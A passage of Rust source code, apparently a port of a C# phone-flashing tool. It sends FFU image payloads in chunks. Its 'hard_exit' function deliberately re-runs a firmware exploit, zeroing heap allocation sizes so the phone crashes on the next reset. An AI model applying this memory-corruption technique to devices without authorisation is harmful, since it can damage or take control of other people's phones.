                    let (part, offset) = source(payload, j)?;
                    buffer.put(chunk_len * j, part, offset, chunk)?;
                }
            }
            if payload.target_locations.len() != 1 {
                buffer = ChunkBuffer::zeroed(chunk_len);
            }
            if payload.chunk_count == 1 {
                let (part, offset) = source(payload, 0)?;
                buffer.put(chunk_len * in_buffer, part, offset, chunk)?;
            }
            in_buffer += 1;

            if send {
                let progress = if input.show_progress {
                    ((start + i + 1) * 100 / total) as i32
                } else {
                    0
                };
                let data = PayloadData::Chunks(std::mem::take(&mut buffer));
                self.chunks_done = self.chunks_done.wrapping_add(1);
                let command = if older && data.len() == chunk_len {
                    Command::SendFfuPayloadV1 {
                        data,
                        progress,
                        chunks_done: self.chunks_done,
                    }
                } else {
                    Command::SendFfuPayloadV2 {
                        data,
                        progress,
                        chunks_done: self.chunks_done,
                    }
                };
                Self::send(steps, command);
                send = false;
                in_buffer = 0;
                buffer = ChunkBuffer::zeroed(max_payload as usize);
            } else {
                self.chunks_done = self.chunks_done.wrapping_add(1);
            }
        }
        Ok(())
    }

    /// What the C# sends after a successful flash when the flashing status
    /// must not be written: the same exploit again, with the sizes in the
    /// heads of the security and store header allocations set to 0, so that
    /// the phone crashes when it frees them at the following `ResetPhone`.
    pub fn hard_exit(&mut self) -> Result<Vec<Command>> {
        if self.state != AttemptState::Succeeded {
            return Err(Error::Sequence("the attempt did not succeed"));
        }
        self.state = AttemptState::Stopped;
        for id in [self.security, self.store] {
            let head = self.sim.allocation(id).head_start as usize;
            self.sim.write_u32(head + 4, 0)?;
        }
        let mut steps = Vec::new();
        self.fill_gap(&mut steps, true);
        Self::send(
            &mut steps,
            Command::SendFfuHeaderV1 {
                header: self.input.ffu.ffu_header(),
                options: self.options,
            },
        );
        self.exploit_header(&mut steps)?;
        Ok(steps
            .into_iter()
            .filter_map(|step| match step {
                Step::Send(command) => Some(command),
                Step::FlashStarted => None,
            })
            .collect())
    }
}

fn source(payload: &FlashingPayload, index: usize) -> Result<(u32, u64)> {
    match (
        payload.stream_indexes.get(index),
        payload.stream_locations.get(index),
    ) {
        (Some(&part), Some(&offset)) => Ok((part, offset)),
        _ => Err(Error::range(
            "chunk of a payload",
            index as u64,
            1,
            payload.stream_indexes.len(),
        )),
    }
}

#[cfg(test)]
mod tests;
